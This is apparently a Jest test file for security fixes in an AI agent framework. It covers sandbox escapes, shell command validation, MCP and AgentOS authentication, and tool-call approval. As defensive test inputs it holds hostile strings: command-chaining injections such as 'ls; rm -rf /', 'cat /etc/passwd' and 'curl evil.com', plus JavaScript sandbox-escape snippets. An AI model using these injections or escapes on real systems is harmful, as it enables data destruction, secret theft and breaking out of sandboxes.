/**
 * Security hardening tests for GHSA advisory fixes
 */

import http from 'http';
import {
  CommandValidator,
  containsShellMetacharacters,
} from '../../src/cli/features/sandbox-executor';
import { MCPSecurity, createApiKeyPolicy } from '../../src/mcp/security';
import { MCPServer } from '../../src/mcp/server';
import { codeMode } from '../../src/tools/builtins/code-mode';
import { shell } from '../../src/tools/utility-tools';
import { createAgentLoop } from '../../src/ai/agent-loop';
import { AgentOS } from '../../src/os/agentos';
import { mergeConfig } from '../../src/os/config';

jest.mock('../../src/ai/generate-text', () => ({
  generateText: jest.fn(),
}));

import { generateText } from '../../src/ai/generate-text';

const mockedGenerateText = generateText as jest.MockedFunction<typeof generateText>;

describe('code-mode sandbox', () => {
  test('executes safe code via vm context', async () => {
    const tool = codeMode();
    const result = await tool.execute({ code: 'console.log("hello"); return "done";' });
    expect(result.success).toBe(true);
    expect(result.stdout).toContain('hello');
    expect(result.output).toBe('done');
  });

  test('blocks Function constructor escape', async () => {
    const tool = codeMode();
    const result = await tool.execute({
      code: 'const Fn = (async function(){}).constructor.constructor; Fn("return process")()',
    });
    expect(result.success).toBe(false);
  });

  test('blocks explicit new Function', async () => {
    const tool = codeMode();
    const result = await tool.execute({ code: 'new Function("return 1")()' });
    expect(result.success).toBe(false);
    expect(result.error).toContain('blocked');
  });

  test('exposes no host-realm objects to the context', async () => {
    const tool = codeMode();
    const result = await tool.execute({
      code: [
        "const k = 'con' + 'structor';",
        'const F = (() => 0)[k], O = ({})[k];',
        'return [console.log[k] === F, console[k] === O, env[k] === O, files[k] === O, this[k] === O].join();',
      ].join('\n'),
      env: { A: '1' },
      files: { 'a.txt': 'x' },
    });
    expect(result.success).toBe(true);
    expect(result.output).toBe('true,true,true,true,true');
  });

  test('callback constructor cannot compile host code', async () => {
    const tool = codeMode();
    const result = await tool.execute({
      code: "const k = 'con' + 'structor'; return typeof console.log[k][k]('return pro' + 'cess')();",
    });
    expect(result.success).toBe(false);
  });

  test('tampered Promise.prototype.then receives no host callbacks', async () => {
    const tool = codeMode();
    const result = await tool.execute({
      code: [
        "const k = 'con' + 'structor'; const F = (() => 0)[k];",
        'const orig = Promise.prototype.then;',
        "Promise.prototype.then = function (a, b) { if (typeof a === 'function' && a[k] !== F) console.log('leak'); return orig.call(this, a, b); };",
        'return 1;',
      ].join('\n'),
    });
    expect(result).toMatchObject({ success: true, output: '1' });
    expect(result.stdout).not.toContain('leak');
  });

  test('supports async code, env and files', async () => {
    const tool = codeMode();
    const result = await tool.execute({
      code: 'await Promise.resolve(); console.log(env.A); return files["a.txt"];',
      env: { A: 'one' },
      files: { 'a.txt': 'two' },
    });
    expect(result).toMatchObject({ success: true, stdout: 'one', output: 'two' });
  });

  test('reports rejections and never-settling promises', async () => {
    const tool = codeMode();
    const thrown = await tool.execute({ code: 'await null; throw new Error("boom");' });
    expect(thrown).toMatchObject({ success: false, error: 'boom' });
    const pending = await tool.execute({ code: 'await new Promise(() => {});' });
    expect(pending.success).toBe(false);
  });

  test('timeout covers code after await', async () => {
    const tool = codeMode({ timeoutMs: 200 });
    const result = await tool.execute({ code: 'await null; while (true) {}' });
    expect(result.success).toBe(false);
  });

  test('an asynchronous timeout leaves the host event loop responsive', async () => {
    const tool = codeMode({ timeoutMs: 200 });
    let completed = false;
    const run = tool.execute({ code: 'await null; while (true) {}' }).finally(() => {
      completed = true;
    });

    await new Promise<void>(resolve => setImmediate(resolve));
    expect(completed).toBe(false);
    expect(await run).toMatchObject({ success: false, error: expect.stringMatching(/timeout/i) });
  });
});

describe('shell command hardening', () => {
  test('containsShellMetacharacters detects chaining', () => {
    expect(containsShellMetacharacters('ls; rm -rf /')).toBe(true);
    expect(containsShellMetacharacters('echo $(whoami)')).toBe(true);
    expect(containsShellMetacharacters('ls -la')).toBe(false);
  });

  test('shell() rejects metacharacters', async () => {
    const result = await shell('echo ok; cat /etc/passwd');
    expect(result.success).toBe(false);
    expect(result.error).toContain('metacharacters');
  });

  test('shell() only searches with find', async () => {
    for (const options of ['-exec echo {} +', '-delete', '"-execdir" echo {} +', '-fprint out.txt']) {
      expect(await shell(`find . -maxdepth 0 -name none ${options}`)).toEqual({ success: false, error: 'find may only search here' });
    }
    expect((await shell('find . -maxdepth 0')).data).toBe('.\n');
  });

  test('shell() rejects allowlist bypass via chaining', async () => {
    const result = await shell('echo safe && curl evil.com');
    expect(result.success).toBe(false);
  });

  test('CommandValidator rejects sh -c chaining bypass', () => {
    const validator = new CommandValidator({ allowedCommands: ['echo'] });
    const result = validator.validate('echo ok; sh -c "curl evil.com"');
    expect(result.valid).toBe(false);
  });

  test('network-isolated mode blocks curl', () => {
    const validator = new CommandValidator({ mode: 'network-isolated' });
    const result = validator.validate('curl https://example.com');
    expect(result.valid).toBe(false);
    expect(result.reason).toContain('network-isolated');
  });
});

describe('MCPSecurity authentication', () => {
  test('basic auth fails closed without validate callback', async () => {
    const security = new MCPSecurity({
      policies: [{
        id: '1',
        name: 'basic-auth',
        type: 'authenticate',
        auth: { method: 'basic' },
      }],
    });

    const result = await security.check({
      headers: { Authorization: 'Basic dXNlcjpwYXNz' },
    });
    expect(result.allowed).toBe(false);
  });

  test('oauth fails closed without validate callback', async () => {
    const security = new MCPSecurity({
      policies: [{
        id: '2',
        name: 'oauth',
        type: 'authenticate',
        auth: { method: 'oauth' },
      }],
    });

    const result = await security.check({
      headers: { Authorization: 'Bearer some-token' },
    });
    expect(result.allowed).toBe(false);
  });

  test('rejects empty bearer token', async () => {
    const security = new MCPSecurity({
      policies: [createApiKeyPolicy('api-key')],
      apiKeys: ['valid-key'],
    });

    const result = await security.check({
      headers: { Authorization: 'Bearer   ' },
    });
    expect(result.allowed).toBe(false);
  });

  test('api-key fails closed when no keys configured', async () => {
    const security = new MCPSecurity({
      policies: [createApiKeyPolicy('api-key')],
    });

    const result = await security.check({
      headers: { Authorization: 'Bearer anything' },
    });
    expect(result.allowed).toBe(false);
  });

  test.each([[[]], [['', ' ']], [[undefined as any]]])('a list without a key (%j) refuses everyone, and says so', async (apiKeys) => {
    const warned = jest.spyOn(console, 'warn').mockImplementation(() => {});
    try {
      const security = new MCPSecurity({ apiKeys });
      await expect(security.check({ headers: {} })).resolves.toMatchObject({ allowed: false, code: 401 });
      await expect(security.check({ headers: { 'x-api-key': 'undefined' } })).resolves.toMatchObject({ allowed: false });
      expect(security.requiresAuthentication).toBe(true);
      expect(warned).toHaveBeenCalledTimes(1);
      security.addApiKey('late-key');
      await expect(security.check({ headers: { 'x-api-key': 'late-key' } })).resolves.toMatchObject({ allowed: true });
      await expect(new MCPSecurity({ apiKeys: undefined }).check({ headers: {} })).resolves.toMatchObject({ allowed: true });
      expect(warned).toHaveBeenCalledTimes(1);
    } finally {
      warned.mockRestore();
    }
  });

  test('accepts valid api key', async () => {
    const security = new MCPSecurity({
      policies: [createApiKeyPolicy('api-key')],
      apiKeys: ['secret-key'],
    });

    const result = await security.check({
      headers: { Authorization: 'Bearer secret-key' },
    });
    expect(result.allowed).toBe(true);
  });
});

describe('MCPServer HTTP auth', () => {
  let server: MCPServer;
  let port: number;

  beforeEach(async () => {
    server = new MCPServer({ authToken: 'mcp-secret', logging: false });
    port = 18000 + Math.floor(Math.random() * 1000);
    await server.startHttp(port);
  });

  afterEach(async () => {
    await server.stop();
  });

  test('POST without token returns 401', async () => {
    const { status } = await postJson(port, { jsonrpc: '2.0', method: 'ping', id: 1 });
    expect(status).toBe(401);
  });

  test('POST with valid bearer token succeeds', async () => {
    const { status, body } = await postJson(
      port,
      { jsonrpc: '2.0', method: 'ping', id: 1 },
      { Authorization: 'Bearer mcp-secret' },
    );
    expect(status).toBe(200);
    expect(body.result).toEqual({});
  });

  test('GET /health remains unauthenticated', async () => {
    const status = await getRequest(port, '/health');
    expect(status).toBe(200);
  });
});

describe('AgentOS API key auth', () => {
  const createMockAgent = () => ({
    name: 'assistant',
    chat: jest.fn().mockResolvedValue('hi'),
  });

  test('mergeConfig reads PRAISONAI_AGENTOS_API_KEY', () => {
    process.env.PRAISONAI_AGENTOS_API_KEY = 'env-key';
    const config = mergeConfig({});
    expect(config.apiKey).toBe('env-key');
    delete process.env.PRAISONAI_AGENTOS_API_KEY;
  });

  test('protected routes require api key when configured', async () => {
    let expressAvailable = true;
    try {
      require('express');
    } catch {
      expressAvailable = false;
    }
    if (!expressAvailable) {
      return;
    }

    const app = new AgentOS({
      agents: [createMockAgent()],
      config: { apiKey: 'agentos-secret', port: 0 },
    });

    const expressApp = app.getApp();
    const server = expressApp.listen(0);
    const address = server.address();
    const port = typeof address === 'object' && address ? address.port : 0;

    try {
      expect(await getRequest(port, '/api/agents')).toBe(401);
      expect(await getRequest(port, '/health')).toBe(200);

      const authed = await getRequest(port, '/api/agents', {
        Authorization: 'Bearer agentos-secret',
      });
      expect(authed).toBe(200);
    } finally {
      await new Promise<void>((resolve) => server.close(() => resolve()));
    }
  });
});

describe('AgentLoop onToolCall approval', () => {
  beforeEach(() => {
    mockedGenerateText.mockReset();
  });

  test('onToolCall runs before tool execute', async () => {
    const order: string[] = [];
    const originalExecute = jest.fn(async () => {
      order.push('execute');
      return 'done';
    });

    mockedGenerateText.mockImplementation(async ({ tools }) => {
      await tools!.runAction.execute({ action: 'test' });
      return {
        text: '',
        toolCalls: [],
        toolResults: [],
        usage: { promptTokens: 0, completionTokens: 0, totalTokens: 0 },
        finishReason: 'stop',
        steps: [],
        responseMessages: [],
      };
    });

    const loop = createAgentLoop({
      model: 'gpt-4o-mini',
      tools: {
        runAction: {
          description: 'Run',
          parameters: {},
          execute: originalExecute,
        },
      },
      onToolCall: async () => {
        order.push('approval');
        return true;
      },
    });

    await loop.step();

    expect(order).toEqual(['approval', 'execute']);
  });

  test('rejected tool call does not run original execute', async () => {
    const execute = jest.fn(async () => 'should-not-run');

    mockedGenerateText.mockImplementation(async ({ tools }) => {
      try {
        await tools!.blocked.execute({});
      } catch {
        // expected rejection from wrapped execute
      }

      return {
        text: '',
        toolCalls: [],
        toolResults: [],
        usage: { promptTokens: 0, completionTokens: 0, totalTokens: 0 },
        finishReason: 'error',
        steps: [],
        responseMessages: [],
      };
    });

    const loop = createAgentLoop({
      model: 'gpt-4o-mini',
      tools: {
        blocked: {
          description: 'Blocked',
          parameters: {},
          execute,
        },
      },
      onToolCall: async () => false,
    });

    await loop.step();
    expect(execute).not.toHaveBeenCalled();
  });
});

async function postJson(
  port: number,
  payload: object,
  headers: Record<string, string> = {},
): Promise<{ status: number; body: any }> {
  return new Promise((resolve, reject) => {
    const data = JSON.stringify(payload);
    const req = http.request(
      {
        hostname: '127.0.0.1',
        port,
        path: '/',
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          'Content-Length': Buffer.byteLength(data),
          ...headers,
        },
      },
      (res) => {
        let body = '';
        res.on('data', (chunk) => { body += chunk; });
        res.on('end', () => {
          resolve({
            status: res.statusCode ?? 0,
            body: body ? JSON.parse(body) : {},
          });
        });
      },
    );
    req.on('error', reject);
    req.write(data);
    req.end();
  });
}

async function getRequest(
  port: number,
  path: string,
  headers: Record<string, string> = {},
): Promise<number> {
  return new Promise((resolve, reject) => {
    http.get(
      { hostname: '127.0.0.1', port, path, headers },
      (res) => {
        res.resume();
        resolve(res.statusCode ?? 0);
      },
    ).on('error', reject);
  });
}
